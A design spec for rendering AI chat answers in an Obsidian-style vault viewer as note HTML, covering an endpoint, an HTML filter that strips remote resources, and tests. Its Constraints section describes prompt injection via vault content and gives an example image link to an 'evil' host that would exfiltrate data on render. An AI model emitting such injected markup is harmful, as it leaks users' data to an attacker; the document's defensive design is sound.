# Chat answers rendered like notes — Design

Date: 2026-12-10
Status: approved in conversation (approach A); awaiting written-spec review.

## Goal

Assistant answers in the Vault Agent Chat panel render and behave like an
Obsidian note in the reader: wiki-links, embeds (`![[...]]`), callouts, KaTeX,
Shiki code, Mermaid, inline `#tags`, images from the vault. Clicking a note link
in the chat opens that note in the workspace without a full page reload; hovering
it shows the same hover preview as in the reader.

## Constraints

- **Model output is untrusted.** Vault content can carry prompt injection, so an
  answer may contain attacker-chosen Markdown/HTML. The note sanitizer
  (`NOTE_SANITIZE_SCHEMA`) allows remote images, iframes, video and audio; rendering
  answers with it alone would let an injected `![](https://evil/?q=…)` exfiltrate
  data the moment the answer renders. Chat output therefore gets an extra filter
  that removes every remote resource load (see §2).
- The note pipeline (`parseNoteMarkdown`) is server-only (Node fs, Shiki); it cannot
  run in the browser.
- Feature stays behind `AGENT_ENABLED=1`; route handlers export no segment config
  (`cacheComponents`).
- Existing `NoteReader` behavior and tests must not change.

## Approach (A — server render when a message ends)

While an answer streams, the chat keeps the current lightweight client renderer
(`renderAssistantMarkdown`). When the assistant message is `done` (normal end,
`Dừng`, or run error), the client posts its text to a render endpoint and swaps in
the returned note HTML. Rejected: rendering inside the runner and pushing HTML over
AG-UI (couples runner to parser, nothing on abort) and rendering on every delta
(too many requests).

## Design

### 1. Render endpoint — `POST /api/v/<vault>/agent/render`

File: `web/src/app/api/v/[vault]/agent/render/route.ts`, logic in
`web/src/lib/agent/render-answer.ts` (testable with injected deps, like the run route).

- 404 `{ "error": "Not found" }` unless `agentEnabled()`; unknown vault → existing
  `vaultNotFoundResponse()`.
- Same request guards as the run route, with the same codes: non-JSON content type
  → 415 `unsupported_media_type`; cross-site `Origin` → 403 `forbidden_origin`.
  `isJsonContentType`, `originAllowed` and the bounded body reader move from the run
  route into `web/src/lib/agent/request-guards.ts`; both routes import them.
- Body `{ "markdown": string }`; raw body > 65,536 bytes → 413 `body_too_large`;
  invalid JSON or missing/non-string `markdown` → 400.
- Renders with `parseNoteMarkdown(markdown, "", index)` (empty current slug, so
  `[[#heading]]` self-links have no target and render as plain text), then
  `filterChatHtml(html, vault)` (§2). Response `{ "html": string }`, header
  `Cache-Control: no-store`.
- Render failure → 500 `{ "error": "Render failed" }` (the client falls back).

### 2. Chat HTML filter — `web/src/lib/agent/note-html.ts`

`filterChatHtml(html: string, vault: string): string`, applied after the note
sanitizer, using `rehype-parse` / `rehype-stringify` (already dependencies):

- `img`, `video`, `audio`, `source`, `track`, `iframe`, and `picture` children:
  kept only when `src` is a same-origin vault asset path
  (`/api/v/<encoded vault>/assets/…`). Otherwise the element is replaced by
  `<a href="<src>" target="_blank" rel="noopener noreferrer">` with its alt/title
  text (or the URL) — only when the URL is http(s); any other scheme is dropped.
- `poster`, `srcset` and `style` attributes containing `url(` are removed.
- External `<a href="http(s)://…">` gets `target="_blank"` and
  `rel="noopener noreferrer"`.
- Pure and node-safe; no DOM.

### 3. `NoteProse` — shared interactive prose

New `web/src/components/obsidian/note-prose.tsx`, extracted from `NoteReader`:
the prose `div` (`obsidian-prose vault-content`), the click handler (internal note
links, `#hash` anchors, inline-tag buttons → `openSearchWithQuery`, zoomable
images → lightbox), the code-copy button injection, Mermaid host hydration, the
`HoverPreview` and the `ImageLightbox`.

Props: `html`, `idPrefix` (Mermaid host ids, replaces `note.slug`),
`onInternalLinkClick?`, `className?`, and `proseRef` forwarding so `NoteReader`
keeps its quote-highlight effect on the same element. `NoteReader` renders
`NoteProse` in place of its inline prose block; its output DOM stays the same.

### 4. Chat rendering

- `AssistantText` (`chat-message.tsx`): while `!done` or until the server HTML
  arrives, render the lightweight HTML as today. When `done`, call
  `renderAnswer(vault, text)` from a new client helper (`lib/agent/client.ts`),
  cache the result per item id in component state, and render
  `<NoteProse html=… idPrefix={`chat-${item.id}`} onInternalLinkClick=… />` with a
  compact class (`text-xs`, tighter headings/margins) scoped under `.agent-note`.
- Request failure or empty HTML → keep the lightweight render silently.
- Aborts the fetch on unmount.
- Link click (no modifier) → `router.push(noteHref(vault, slug))`; Ctrl/Cmd/Shift
  click keeps the browser default (new tab/window).
- `ChatMessage` gets a `vault` prop from `ChatPanel` (which already has it);
  `NoteProse` itself reads the vault via `useVault()` like the reader does.

### 5. Prompt

`lib/agent/prompt.ts`: cite notes with `[[Note title]]` or `[[Note title#Heading]]`;
callouts (`> [!note]`) and `$…$` math are allowed; embed `![[...]]` only when the
user asks to see content inline; never use remote images or raw HTML.

## Error handling

| Case | Behavior |
|---|---|
| Endpoint 4xx/5xx or network error | Keep lightweight render, no error item |
| Link to a missing note | Rendered as unresolved (dimmed), not clickable — same as reader |
| Embed of a huge note | Same depth/size limits as the reader pipeline |
| Remote image/iframe/video in answer | Replaced by an external link (§2) |

## Testing

- `tests/lib/agent/note-html.test.ts`: remote `img`/`iframe`/`video`/`source` →
  link; vault asset `img` kept; `javascript:` src dropped; external `a` gets
  target/rel; `style` with `url(` removed.
- `tests/lib/agent/render-answer.test.ts`: disabled → 404; unknown vault → 404;
  wrong content type → 415; cross origin → 403; > 64 KB → 413; bad body → 400;
  `[[Note]]` → `href` = `noteHref(vault, slug)`; remote image filtered.
- `tests/components/agent/chat-message.test.tsx`: done answer fetches and renders
  server HTML; fetch failure keeps the lightweight HTML; clicking an internal link
  calls `router.push(noteHref(...))`; Ctrl+click does not.
- Existing `NoteReader` tests pass unchanged after the `NoteProse` extraction.
- `npm test`, `npm run lint`, `npx tsc --noEmit`.

## Out of scope

Persisting rendered answers, editing answers, rendering user messages as notes,
server-side caching of rendered answers.
